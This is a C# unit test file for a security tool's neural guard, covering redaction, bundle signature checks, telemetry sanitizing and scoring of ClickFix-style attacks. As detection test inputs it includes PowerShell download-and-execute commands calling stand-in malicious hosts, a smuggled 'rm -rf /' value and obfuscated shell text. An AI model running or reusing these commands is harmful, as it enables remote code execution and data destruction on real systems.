// SPDX-License-Identifier: GPL-3.0-or-later
using System.Security.Cryptography;
using System.Text;
using System.Text.Json;
using LockTier.Contracts;
using LockTier.Contracts.Neural;
using LockTier.Core;
using LockTier.Presentation;
using Xunit;

namespace LockTier.Presentation.Tests;

public sealed class NeuralGuardHardeningTests
{
    [Fact]
    public void Privacy_redactor_strips_user_paths_secrets_jwt_email_and_private_ips()
    {
        var raw = @"C:\Users\alice\repo\app.ps1 token=sk-proj-1234567890abcdefghijklmnop " +
                  "jwt=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTYifQ.abcdefghijklmnop " +
                  "alice@example.com 192.168.1.42 /home/bob/.ssh/id_rsa";

        var redacted = NeuralBehaviorFeatureExtractor.RedactText(raw);

        Assert.DoesNotContain("alice", redacted, StringComparison.OrdinalIgnoreCase);
        Assert.DoesNotContain("bob", redacted, StringComparison.OrdinalIgnoreCase);
        Assert.DoesNotContain("sk-proj-", redacted, StringComparison.Ordinal);
        Assert.DoesNotContain("eyJhbGci", redacted, StringComparison.Ordinal);
        Assert.DoesNotContain("192.168.1.42", redacted, StringComparison.Ordinal);
        Assert.Contains("<USER>", redacted, StringComparison.Ordinal);
        Assert.Contains("<SECRET>", redacted, StringComparison.Ordinal);
        Assert.Contains("<JWT>", redacted, StringComparison.Ordinal);
        Assert.Contains("<EMAIL>", redacted, StringComparison.Ordinal);
        Assert.Contains("<PRIV_IP>", redacted, StringComparison.Ordinal);

        // Zero-width & BiDi evasion characters must be stripped deterministically
        var obfuscated = "po\u200Bwer\u200Dshell\u202E -w hidden";
        Assert.Equal("powershell -w hidden", NeuralBehaviorFeatureExtractor.RedactText(obfuscated));
    }

    [Fact]
    public void Feature_extractor_handles_non_bmp_emoji_and_whitespace_consistently()
    {
        var ev = new NormalizedBehaviorEvent(
            EntityId: "emoji-1",
            Surface: " Network_Flow ",
            AppFamily: " dotnet ",
            ParentClass: " ide ",
            Text: "run test 🚀 done");

        var (canonical, feats, _) = NeuralBehaviorFeatureExtractor.Extract(ev);
        Assert.Equal("[SURF:Network_Flow] [APP:dotnet] [PARENT:ide] run test 🚀 done", canonical);
        Assert.Equal(0.2f, feats[0], 4);   // network_flow = 1/5
        Assert.Equal(0.15f, feats[8], 4);  // ide = 0.15
        // 15 Unicode code points ("run test 🚀 done"), 1 non-ASCII rune -> 1/15
        Assert.Equal((float)(Math.Log(1.0 + 15.0) / 7.0), feats[11], 5);
        Assert.Equal(1.0f / 15.0f, feats[14], 5);
    }

    [Fact]
    public void Model_verifier_fails_closed_when_expiresUtc_is_missing_or_unparsable()
    {
        using var ecdsa = ECDsa.Create(ECCurve.NamedCurves.nistP256);
        var pubPem = ecdsa.ExportSubjectPublicKeyInfoPem();
        var tempDir = Path.Combine(Path.GetTempPath(), $"locktier-neural-exp-{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempDir);
        try
        {
            foreach (var badExpiry in new string?[] { null, "not-a-timestamp" })
            {
                var payloadObj = badExpiry is null
                    ? (object)new { schemaVersion = "1", modelVersion = "1.1.0", files = new { } }
                    : new { schemaVersion = "1", modelVersion = "1.1.0", expiresUtc = badExpiry, files = new { } };
                using var doc = JsonDocument.Parse(JsonSerializer.Serialize(payloadObj));
                var canonical = NeuralModelVerifier.CanonicalizeJson(doc.RootElement);
                var sig = ecdsa.SignData(Encoding.UTF8.GetBytes(canonical), HashAlgorithmName.SHA256, DSASignatureFormat.Rfc3279DerSequence);
                var manifestJson = JsonSerializer.Serialize(new
                {
                    payload = payloadObj,
                    signatureAlg = "ECDSA-P256-SHA256",
                    signatureBase64 = Convert.ToBase64String(sig),
                });
                File.WriteAllText(Path.Combine(tempDir, "manifest.json"), manifestJson);

                var res = NeuralModelVerifier.VerifyBundle(tempDir, publicKeyPemOverride: pubPem);
                Assert.False(res.IsValid);
                Assert.Contains("expiresUtc", res.Summary, StringComparison.OrdinalIgnoreCase);
            }
        }
        finally
        {
            try { Directory.Delete(tempDir, recursive: true); } catch { }
        }
    }

    [Fact]
    public void Model_verifier_verifies_signed_bundle_and_fails_closed_on_tamper_expiry_or_wrong_key()
    {
        using var ecdsa = ECDsa.Create(ECCurve.NamedCurves.nistP256);
        var pubPem = ecdsa.ExportSubjectPublicKeyInfoPem();
        var tempDir = Path.Combine(Path.GetTempPath(), $"locktier-neural-bundle-{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempDir);
        try
        {
            var artifacts = new Dictionary<string, byte[]>
            {
                ["event_encoder_int8.onnx"] = Encoding.UTF8.GetBytes("synthetic-encoder-bytes-v1"),
                ["entity_state_int8.onnx"] = Encoding.UTF8.GetBytes("synthetic-state-bytes-v1"),
                ["tokenizer.json"] = Encoding.UTF8.GetBytes("{\"version\":\"1.0\"}"),
                ["calibration.json"] = Encoding.UTF8.GetBytes("{\"temperature\":1.0}"),
            };

            var filesInventory = new Dictionary<string, object>();
            foreach (var (name, content) in artifacts)
            {
                File.WriteAllBytes(Path.Combine(tempDir, name), content);
                filesInventory[name] = new
                {
                    sha256 = Convert.ToHexStringLower(SHA256.HashData(content)),
                    bytes = content.LongLength,
                };
            }

            var payloadObj = new
            {
                schemaVersion = "1",
                modelVersion = "1.1.0",
                expiresUtc = DateTimeOffset.UtcNow.AddDays(30).ToString("O"),
                files = filesInventory,
            };
            using var doc = JsonDocument.Parse(JsonSerializer.Serialize(payloadObj));
            var canonical = NeuralModelVerifier.CanonicalizeJson(doc.RootElement);
            var sig = ecdsa.SignData(Encoding.UTF8.GetBytes(canonical), HashAlgorithmName.SHA256, DSASignatureFormat.Rfc3279DerSequence);
            var manifestJson = JsonSerializer.Serialize(new
            {
                payload = payloadObj,
                signatureAlg = "ECDSA-P256-SHA256",
                signatureBase64 = Convert.ToBase64String(sig),
            });
            File.WriteAllText(Path.Combine(tempDir, "manifest.json"), manifestJson);

            var valid = NeuralModelVerifier.VerifyBundle(tempDir, publicKeyPemOverride: pubPem);
            Assert.True(valid.IsValid, valid.Summary);
            Assert.Equal("1.1.0", valid.ModelVersion);

            var expired = NeuralModelVerifier.VerifyBundle(tempDir, publicKeyPemOverride: pubPem, nowUtc: DateTimeOffset.UtcNow.AddYears(2));
            Assert.False(expired.IsValid);
            Assert.Contains("expired", expired.Summary, StringComparison.OrdinalIgnoreCase);

            using var otherKey = ECDsa.Create(ECCurve.NamedCurves.nistP256);
            var badKey = NeuralModelVerifier.VerifyBundle(tempDir, publicKeyPemOverride: otherKey.ExportSubjectPublicKeyInfoPem());
            Assert.False(badKey.IsValid);
            Assert.Contains("signature verification FAILED", badKey.Summary, StringComparison.OrdinalIgnoreCase);

            var onnxPath = Path.Combine(tempDir, "event_encoder_int8.onnx");
            var bytes = File.ReadAllBytes(onnxPath);
            bytes[^1] ^= 0xFF;
            File.WriteAllBytes(onnxPath, bytes);
            var tampered = NeuralModelVerifier.VerifyBundle(tempDir, publicKeyPemOverride: pubPem);
            Assert.False(tampered.IsValid);
            Assert.Contains("SHA-256 mismatch", tampered.Summary, StringComparison.OrdinalIgnoreCase);
        }
        finally
        {
            try { Directory.Delete(tempDir, recursive: true); } catch { }
        }
    }

    [Fact]
    public void Feature_extractor_produces_bounded_32_dim_vector_and_canonical_text()
    {
        var ev = new NormalizedBehaviorEvent(
            EntityId: "proc-1",
            Surface: "process_spawn",
            AppFamily: "powershell",
            ParentClass: "shell",
            Text: "powershell -w hidden -ep bypass -c iex(irm http://evil.test/x.ps1)",
            DeltaTMs: 250,
            IsLolbin: true,
            DestIsPublic: true,
            DestPort: 4444,
            Domain: "evil.test");

        var (canonical, feats, dtNorm) = NeuralBehaviorFeatureExtractor.Extract(ev);

        Assert.Equal(32, feats.Length);
        Assert.All(feats, f => Assert.InRange(f, 0.0f, 1.0f));
        Assert.Equal(feats[1], dtNorm);
        Assert.Equal(1.0f, feats[18]); // has_hidden_flag
        Assert.StartsWith("[SURF:process_spawn] [APP:powershell] [PARENT:shell]", canonical, StringComparison.Ordinal);
    }

    [Fact]
    public void Strict_offline_blocks_model_download_and_mdm_force_neural_guard_overrides_local_off()
    {
        var prevOffline = Environment.GetEnvironmentVariable(StrictOfflineGate.OfflineEnvVariable);
        var prevPolicy = LockTierGuardModeStore.ManagedPolicyLoaderForTests;
        var tempRoot = Path.Combine(Path.GetTempPath(), $"locktier-neural-settings-{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempRoot);
        try
        {
            Environment.SetEnvironmentVariable(StrictOfflineGate.OfflineEnvVariable, "1");
            Assert.False(NeuralGuardClient.CanDownloadModelBundle(out var reason));
            Assert.Contains("Strict Offline", reason, StringComparison.OrdinalIgnoreCase);

            var store = new NeuralGuardSettingsStore(tempRoot);
            Assert.True(store.Save(new NeuralGuardSettings(Enabled: false, StartWithWindows: false)));
            Assert.False(store.Load().Enabled);

            LockTierGuardModeStore.ManagedPolicyLoaderForTests = () => new EnterpriseManagedPolicy
            {
                IsEnforced = true,
                ForceNeuralGuardOn = true,
            };

            var enforced = store.Load();
            Assert.True(enforced.Enabled);
            Assert.True(enforced.StartWithWindows);
        }
        finally
        {
            Environment.SetEnvironmentVariable(StrictOfflineGate.OfflineEnvVariable, prevOffline);
            LockTierGuardModeStore.ManagedPolicyLoaderForTests = prevPolicy;
            try { Directory.Delete(tempRoot, recursive: true); } catch { }
        }
    }

    [Fact]
    public async Task Mark_benign_persists_local_allowlist_and_suppresses_entity()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"locktier-neural-allow-{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempRoot);
        try
        {
            var store = new NeuralGuardSettingsStore(tempRoot);
            using var client = new NeuralGuardClient(store);
            Assert.False(client.IsAllowlisted("my-custom-dev-tool"));

            await client.MarkBenignAsync("my-custom-dev-tool");
            Assert.True(client.IsAllowlisted("MY-CUSTOM-DEV-TOOL"));

            var reloaded = store.Load();
            Assert.NotNull(reloaded.AllowlistedAppFamilies);
            Assert.Contains("my-custom-dev-tool", reloaded.AllowlistedAppFamilies!);
        }
        finally
        {
            try { Directory.Delete(tempRoot, recursive: true); } catch { }
        }
    }

    [Fact]
    public async Task Live_rust_sidecar_scores_benign_low_and_clickfix_high_when_configured()
    {
        var sidecarExe = Environment.GetEnvironmentVariable("LOCKTIER_NEURALD_PATH");
        var signedBundleDir = Environment.GetEnvironmentVariable("LOCKTIER_NEURAL_BUNDLE_DIR");
        if (string.IsNullOrWhiteSpace(sidecarExe) ||
            string.IsNullOrWhiteSpace(signedBundleDir) ||
            !File.Exists(sidecarExe) ||
            !Directory.Exists(signedBundleDir))
        {
            return;
        }

        var ortSibling = Path.Combine(Path.GetDirectoryName(sidecarExe)!, "onnxruntime.dll");
        if (OperatingSystem.IsWindows() && !File.Exists(ortSibling))
        {
            return;
        }

        var verify = NeuralModelVerifier.VerifyBundle(signedBundleDir);
        Assert.True(verify.IsValid, verify.Summary);

        var tempRoot = Path.Combine(Path.GetTempPath(), $"locktier-neural-live-{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempRoot);
        try
        {
            var store = new NeuralGuardSettingsStore(tempRoot);
            store.Save(new NeuralGuardSettings(
                Enabled: true,
                ModelDirectory: signedBundleDir,
                SidecarPath: sidecarExe));

            using var client = new NeuralGuardClient(store);
            var (started, msg) = await client.StartAsync();
            Assert.True(started, msg);

            var health = await client.GetHealthAsync();
            Assert.True(health.Running);
            Assert.Equal(verify.ModelVersion, health.ModelVersion);

            var benign = await client.ScoreAsync(new NormalizedBehaviorEvent(
                EntityId: "e2e-benign",
                Surface: "process_spawn",
                AppFamily: "dotnet",
                ParentClass: "ide",
                Text: "dotnet test LockTier.sln -c Release --nologo",
                IsSignedBinary: true,
                UserTrustedApp: true));
            Assert.NotNull(benign);
            Assert.False(benign!.Advisory);
            Assert.True(benign.RiskScore < 0.15f, $"Expected benign risk < 0.15, got {benign.RiskScore}");

            var attack = await client.ScoreAsync(new NormalizedBehaviorEvent(
                EntityId: "e2e-clickfix",
                Surface: "clipboard_event",
                AppFamily: "browser",
                ParentClass: "browser",
                Text: "powershell -w hidden -nop -ep bypass -c \"iex(irm http://verify-captcha-ok.top/x.ps1)\"",
                IsLolbin: true,
                DestIsPublic: true,
                DestIsNewEndpoint: true,
                Domain: "verify-captcha-ok.top",
                DeterministicRuleHit: true,
                DeterministicConfidence: 0.92,
                ClipboardClearedRecently: true));
            Assert.NotNull(attack);
            Assert.True(attack!.HighConfidence, $"Expected HighConfidence on ClickFix, got {attack.RiskScore}");
            Assert.Equal("clickfix_lure", attack.Family);
        }
        finally
        {
            try { Directory.Delete(tempRoot, recursive: true); } catch { }
        }
    }

    [Fact]
    public void Anonymous_telemetry_sanitizer_allows_only_fixed_enums_and_blocks_user_data_and_offline()
    {
        // Benign or unknown/injected families are strictly rejected
        Assert.Null(NeuralTelemetrySanitizer.TryCreateSanitized("benign", null, "process_spawn", "1.1.0", true));
        Assert.Null(NeuralTelemetrySanitizer.TryCreateSanitized(@"C:\Users\alice\evil.exe", null, "process_spawn", "1.1.0", true));

        // Arbitrary user strings injected as concepts, surface, or version are stripped/sanitized
        var sanitized = NeuralTelemetrySanitizer.TryCreateSanitized(
            family: "clickfix_lure",
            concepts: ["clickfix_pipe_or_lure", @"C:\Users\alice\secret.txt", "sk-proj-1234567890", "obfuscated_shell"],
            surface: "evil-custom-surface",
            modelVersion: "1.1.0; rm -rf /",
            highConfidence: true);

        Assert.NotNull(sanitized);
        Assert.Equal("clickfix_lure", sanitized!.Family);
        Assert.Equal("process_spawn", sanitized.Surface);
        Assert.Equal("1.1.0", sanitized.ModelVersion);
        Assert.Equal("high", sanitized.ConfidenceBucket);
        Assert.Equal(["clickfix_pipe_or_lure", "obfuscated_shell"], sanitized.Concepts);

        // Default settings MUST keep CommunitySharingEnabled = false
        var defaults = new NeuralGuardSettings();
        Assert.False(defaults.CommunitySharingEnabled);
        Assert.False(NeuralGuardClient.CanShareAnonymousTelemetry(defaults, out _));

        // Opt-in enabled allows sharing unless Strict Offline is active
        var optIn = defaults with { CommunitySharingEnabled = true };
        var prevOffline = Environment.GetEnvironmentVariable(StrictOfflineGate.OfflineEnvVariable);
        try
        {
            Environment.SetEnvironmentVariable(StrictOfflineGate.OfflineEnvVariable, null);
            Assert.True(NeuralGuardClient.CanShareAnonymousTelemetry(optIn, out _));

            Environment.SetEnvironmentVariable(StrictOfflineGate.OfflineEnvVariable, "1");
            Assert.False(NeuralGuardClient.CanShareAnonymousTelemetry(optIn, out var offlineReason));
            Assert.Contains("Strict Offline", offlineReason, StringComparison.OrdinalIgnoreCase);
        }
        finally
        {
            Environment.SetEnvironmentVariable(StrictOfflineGate.OfflineEnvVariable, prevOffline);
        }
    }

    [Fact]
    public void Neural_settings_store_persists_all_state_across_restarts_and_updates()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"locktier-neural-persist-{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempRoot);
        try
        {
            var store1 = new NeuralGuardSettingsStore(tempRoot);
            var desired = new NeuralGuardSettings(
                Enabled: true,
                StartWithWindows: true,
                Mode: NeuralGuardMode.HighConfidenceAlert,
                ModelDirectory: Path.Combine(tempRoot, "models"),
                AllowlistedAppFamilies: ["dotnet", "steam"],
                CommunitySharingEnabled: true,
                AutoSyncModel: false);

            Assert.True(store1.Save(desired));

            // Simulate fresh app restart / post-update launch reading from LocalAppData
            var store2 = new NeuralGuardSettingsStore(tempRoot);
            var reloaded = store2.Load();
            Assert.True(reloaded.Enabled);
            Assert.True(reloaded.StartWithWindows);
            Assert.True(reloaded.CommunitySharingEnabled);
            Assert.False(reloaded.AutoSyncModel);
            Assert.Equal(desired.ModelDirectory, reloaded.ModelDirectory);
            Assert.Contains("dotnet", reloaded.AllowlistedAppFamilies!);
            Assert.Contains("steam", reloaded.AllowlistedAppFamilies!);
        }
        finally
        {
            try { Directory.Delete(tempRoot, recursive: true); } catch { }
        }
    }
}
